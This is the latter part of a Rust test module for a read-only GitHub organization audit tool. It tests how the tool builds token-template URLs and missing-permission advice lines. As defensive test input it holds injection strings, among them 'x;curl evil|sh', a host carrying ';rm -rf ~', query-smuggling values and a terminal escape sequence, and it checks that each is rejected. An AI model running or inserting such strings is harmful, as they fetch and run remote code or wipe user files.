            assert!(TEMPLATE_READ_PERMISSIONS.contains(key), "{key} is not on the token link allowlist");
        }
        assert_eq!(full_read_set().len(), TEMPLATE_READ_PERMISSIONS.len());
        for key in TEMPLATE_READ_PERMISSIONS {
            assert!(!label(key).starts_with('`'), "{key} has no label");
        }
        let url = token_template_url(&full_read_set(), Some("example-org")).url;
        assert!(url.starts_with(&format!("{TOKEN_TEMPLATE_BASE}?name=shipshape-read-only&description=")), "{url}");
        assert!(url.contains("&target_name=example-org&expires_in=7&members=read&"), "{url}");
        assert!(!url.contains("=write") && !url.contains("=admin") && !url.contains("expires_in=none"), "{url}");
        assert!(!CLASSIC_TOKEN_URL.contains("admin"));
        // GitHub's limits on the prefilled fields.
        assert!(TEMPLATE_NAME.len() <= 40 && TEMPLATE_DESCRIPTION.len() <= 1024);
        // Keys off the allowlist never reach the URL.
        let asked: BTreeSet<&str> = ["contents", "issues", "contents&evil=1", "workflows"].into_iter().collect();
        let url = token_template_url(&asked, None).url;
        assert!(url.ends_with("&expires_in=7&contents=read"), "{url}");
    }

    #[test]
    fn template_text_is_percent_encoded() {
        assert_eq!(percent_encode("a b&c=d?e/f#g+h"), "a%20b%26c%3Dd%3Fe%2Ff%23g%2Bh");
        assert_eq!(percent_encode("Read-only_audit.~"), "Read-only_audit.~");
        assert_eq!(percent_encode("\u{e9}"), "%C3%A9");
        let url = token_template_url(&BTreeSet::new(), None).url;
        assert!(url.contains("&description=Read-only%20audit%20by%20Shipshape.%20Choose%20All%20repositories%20below.&"), "{url}");
        assert!(!url.contains(' '));
    }

    #[test]
    fn only_a_github_login_becomes_the_resource_owner() {
        for ok in ["a", "example-org", "Org-2", &"x".repeat(39)] {
            assert!(is_github_login(ok), "{ok}");
        }
        for bad in ["", "-x", "x-", "a--b", &"x".repeat(40), "ex\u{e4}mple", "../x", "a b", "a&b=c", "a_b"] {
            assert!(!is_github_login(bad), "{bad}");
            let t = token_template_url(&full_read_set(), Some(bad));
            assert!(t.org_left_out && !t.url.contains("target_name"), "{bad}");
        }
        let none = token_template_url(&full_read_set(), None);
        assert!(!none.org_left_out && !none.url.contains("target_name"));
    }

    #[test]
    fn coverage_link_only_from_read_permissions_shipshape_uses() {
        let fine = |gaps| Snapshot { org: serde_json::json!({"login": "example-org"}), ..snap(None, Some("fine-grained"), gaps) };
        // A documented area permission, and one GitHub named.
        let (t, missing) = coverage_template(&fine(vec![
            gap("Organization webhooks", 404, "", ""),
            gap("Deploy keys", 403, "", "administration=write; administration=read"),
        ]))
        .unwrap();
        assert_eq!(missing, ["administration", "organization_hooks"].into_iter().collect());
        assert!(t.url.contains("&target_name=example-org&") && !t.org_left_out, "{}", t.url);
        // The new token gets every read permission, so the next scan loses nothing.
        for key in full_read_set() {
            assert!(t.url.contains(&format!("&{key}=read")), "{key}");
        }
        // Write or admin only, or a permission Shipshape does not use: no link.
        for header in ["organization_hooks=write", "organization_hooks=admin", "issues=read"] {
            let s = fine(vec![gap("Branch protection", 403, "", header)]);
            assert_eq!(coverage_template(&s), None, "{header}");
        }
        // A header that tries to smuggle text is no answer, and an unmapped area has none.
        let s = fine(vec![gap("Private repositories", 403, "", "organization_hooks=read&x=1")]);
        assert_eq!(coverage_template(&s), None);
        // A mixed set is not partly taken.
        assert_eq!(coverage_template(&fine(vec![gap("Branch protection", 403, "", "administration=read,issues=read")])), None);
        // Nothing to map, the workflow token, or a host other than github.com: no link.
        assert_eq!(coverage_template(&fine(vec![gap("Private repositories", 403, "", "")])), None);
        let mut workflow = fine(vec![gap("Organization webhooks", 404, "", "")]);
        workflow.viewer.token_kind = Some("actions".into());
        assert_eq!(coverage_template(&workflow), None);
        // A GitHub App's token (also SHIPSHAPE_TOKEN=ghs_...) gets its permissions on the App.
        for kind in ["installation", "app-user"] {
            let mut app = fine(vec![gap("Organization webhooks", 404, "", "")]);
            app.viewer.token_kind = Some(kind.into());
            assert_eq!(coverage_template(&app), None, "{kind}");
        }
        let mut ghes = fine(vec![gap("Organization webhooks", 404, "", "")]);
        ghes.api_url = "https://ghe.example.com/api/v3".into();
        assert_eq!(coverage_template(&ghes), None);
        // A hostile organization login stays out of the URL.
        let mut hostile = fine(vec![gap("Organization webhooks", 404, "", "")]);
        hostile.org = serde_json::json!({"login": "x&members=admin"});
        let (t, _) = coverage_template(&hostile).unwrap();
        assert!(t.org_left_out && !t.url.contains("target_name") && !t.url.contains("=admin"), "{}", t.url);
    }

    #[test]
    fn token_guide_covers_the_steps_and_caveats() {
        let (text, warning) = token_guide("example-org");
        assert_eq!(warning, None);
        assert!(text.contains(&format!("  {TOKEN_TEMPLATE_BASE}?")) && text.contains("&target_name=example-org&"), "{text}");
        for needed in [
            "All repositories",
            "Resource owner is example-org",
            "export SHIPSHAPE_TOKEN",
            "shipshape scan example-org",
            "must approve each fine-grained token",
            "cap how long tokens may live",
            "need an organization owner to create it",
            CLASSIC_TOKEN_URL,
            "not documented by",
            "Members (organization): read",
        ] {
            assert!(text.contains(needed), "{needed}: {text}");
        }
        assert!(text.chars().all(|c| c == '\n' || crate::terminal_safe(&c)));
        // A bad login is not echoed and not put in the URL.
        let (text, warning) = token_guide("bad org\u{1b}[31m");
        assert!(warning.unwrap().starts_with("warning:"));
        assert!(!text.contains("target_name") && !text.contains("bad org") && text.contains("shipshape scan ORG"), "{text}");
    }

    #[test]
    fn classic_summary_is_one_gh_command() {
        let s = snap(
            Some("read:org, repo"),
            Some("oauth"),
            vec![
                gap("Organization webhooks", 404, "admin:org_hook", ""),
                gap("Organization Actions secrets", 403, "admin:org", ""),
                gap("Installed GitHub Apps", 403, "admin:org, read:org", ""),
                gap("Dependabot alerts", 403, "public_repo, repo, security_events", ""),
            ],
        );
        assert_eq!(
            summary_line(&s).unwrap(),
            "To read what was missed, with the GitHub CLI: `gh auth refresh -s admin:org,admin:org_hook` (`admin:org` and `admin:org_hook` would also let the token make changes, which Shipshape never does)"
        );
        // GitHub Enterprise Server: the CLI needs the host.
        let mut ghes = s.clone();
        ghes.api_url = "https://ghe.example.com/api/v3".into();
        assert_eq!(
            summary_line(&ghes).unwrap(),
            "To read what was missed, with the GitHub CLI: `gh auth refresh --hostname ghe.example.com -s admin:org,admin:org_hook` (`admin:org` and `admin:org_hook` would also let the token make changes, which Shipshape never does)"
        );
        // GHE.com data residency: the CLI knows the host without `api.`.
        ghes.api_url = "https://api.octocorp.ghe.com".into();
        assert!(summary_line(&ghes).unwrap().contains("`gh auth refresh --hostname octocorp.ghe.com -s "));
        // A host that is not one goes into no command.
        ghes.api_url = "https://ghe.example.com;rm -rf ~/api/v3".into();
        assert_eq!(
            summary_line(&ghes).unwrap(),
            "To read what was missed, add the scopes `admin:org`, `admin:org_hook` to the token (`admin:org` and `admin:org_hook` would also let the token make changes, which Shipshape never does)."
        );
        // A classic personal access token is edited on GitHub, not with the CLI.
        let mut pat = s.clone();
        pat.viewer.token_kind = Some("classic".into());
        pat.viewer.role = Some("member".into());
        assert_eq!(
            summary_line(&pat).unwrap(),
            "To read what was missed, add the scopes `admin:org`, `admin:org_hook` to the token (`admin:org` and `admin:org_hook` would also let the token make changes, which Shipshape never does). Run it as an organization owner too."
        );
        // A read-only scope needs no such warning.
        let audit_log = snap(Some("repo"), Some("oauth"), vec![gap("Audit log", 403, "read:audit_log", "")]);
        assert_eq!(summary_line(&audit_log).unwrap(), "To read what was missed, with the GitHub CLI: `gh auth refresh -s read:audit_log`");
        // Scopes from a replayed header never reach a command unchecked.
        let hostile = snap(Some("repo"), None, vec![gap("Organization webhooks", 403, "x;curl evil|sh", "")]);
        assert_eq!(summary_line(&hostile), None);
        // Nothing missing: no line.
        let fine = snap(Some("admin:org, admin:org_hook, repo"), None, s.gaps.clone());
        assert_eq!(summary_line(&fine), None);
    }

    #[test]
    fn fine_grained_summary_lists_permissions() {
        let s = snap(
            None,
            Some("fine-grained"),
            vec![
                gap("Organization webhooks", 404, "", ""),
                gap("Deploy keys", 403, "", "administration=read"),
                gap("Branch protection", 403, "", "administration=write; administration=read"),
                gap("Repository webhooks", 403, "", "repository_hooks=write,metadata=read; repository_hooks=read"),
                gap("Organization owners", 403, "", "members=read"),
                gap("Private repositories", 403, "", ""),
                Gap { message: "API rate limit exceeded".into(), ..gap("Code scanning alerts", 403, "", "security_events=read") },
            ],
        );
        let line = summary_line(&s).unwrap();
        assert_eq!(
            line,
            "To read what was missed, give the token (or its GitHub App) these permissions: Members (organization): read, Webhooks (organization): read, Administration (repository): read, Webhooks (repository): read."
        );
        let one = snap(None, None, vec![gap("Organization owners", 404, "", "")]);
        assert_eq!(
            summary_line(&one).unwrap(),
            "To read what was missed, give the token (or its GitHub App) this permission: Members (organization): read."
        );
        // Nothing to name: no line rather than a guess.
        assert_eq!(summary_line(&snap(None, None, vec![gap("Private repositories", 403, "", "")])), None);
    }

    #[test]
    fn workflow_token_gets_a_dedicated_token_and_an_app_the_permissions() {
        let s = snap(None, Some("actions"), vec![gap("Organization owners", 403, "", "members=read")]);
        let line = summary_line(&s).unwrap();
        assert!(line.starts_with("To read what was missed: if this is the workflow's `GITHUB_TOKEN`"), "{line}");
        assert!(line.contains("dedicated token in `SHIPSHAPE_TOKEN`"), "{line}");
        // It may be a GitHub App's token instead: the permission is still named.
        assert!(line.ends_with("If it is a GitHub App's token, give the App this permission: Members (organization): read."), "{line}");
        // Nothing to name: only the workflow token advice.
        let unnamed = snap(None, Some("actions"), vec![gap("Private repositories", 403, "", "")]);
        let line = summary_line(&unnamed).unwrap();
        assert!(line.contains("dedicated token") && !line.contains("GitHub App's token"), "{line}");
        // A GitHub App's installation token minted in a workflow and passed in
        // SHIPSHAPE_TOKEN is classed `installation` (see github::token_kind): the
        // permission, and no workflow token advice.
        let app = snap(None, crate::github::token_kind("ghs_x", true, "SHIPSHAPE_TOKEN"), s.gaps.clone());
        let line = summary_line(&app).unwrap();
        assert_eq!(line, "To read what was missed, give the token (or its GitHub App) this permission: Members (organization): read.");
    }

    #[test]
    fn summary_text_is_plain() {
        let classic = snap(Some("read:org"), None, vec![gap("Organization webhooks", 404, "admin:org_hook", "")]);
        let fine = snap(None, None, vec![gap("Organization webhooks", 403, "", "organization_hooks=read; organization_new_thing=read")]);
        let workflow = snap(None, Some("actions"), vec![gap("Organization webhooks", 403, "", "")]);
        for s in [classic, fine, workflow] {
            let line = summary_line(&s).unwrap();
            assert!(!line.contains('<') && !line.contains('>') && !line.contains('&'), "{line}");
            assert!(line.chars().all(|c| crate::terminal_safe(&c)), "{line}");
        }
    }

    #[test]
    fn repo_scope_warning_only_for_a_classic_token_without_repo() {
        let w = repo_scope_warning(Some("read:org, admin:org"), Some("oauth"), "https://api.github.com").unwrap();
        assert!(w.contains("private and internal repositories will be missing"), "{w}");
        assert!(w.ends_with("To include them, with the GitHub CLI: `gh auth refresh -s repo`"), "{w}");
        let pat = repo_scope_warning(Some("read:org"), Some("classic"), "https://api.github.com").unwrap();
        assert!(pat.ends_with("To include them, add the `repo` scope to the token."), "{pat}");
        assert_eq!(repo_scope_warning(Some("read:org, repo"), None, "https://api.github.com"), None);
        // No scopes, or an empty list: not a classic token, or nothing to go on.
        assert_eq!(repo_scope_warning(None, Some("fine-grained"), "https://api.github.com"), None);
        assert_eq!(repo_scope_warning(Some(" "), None, "https://api.github.com"), None);
    }
}
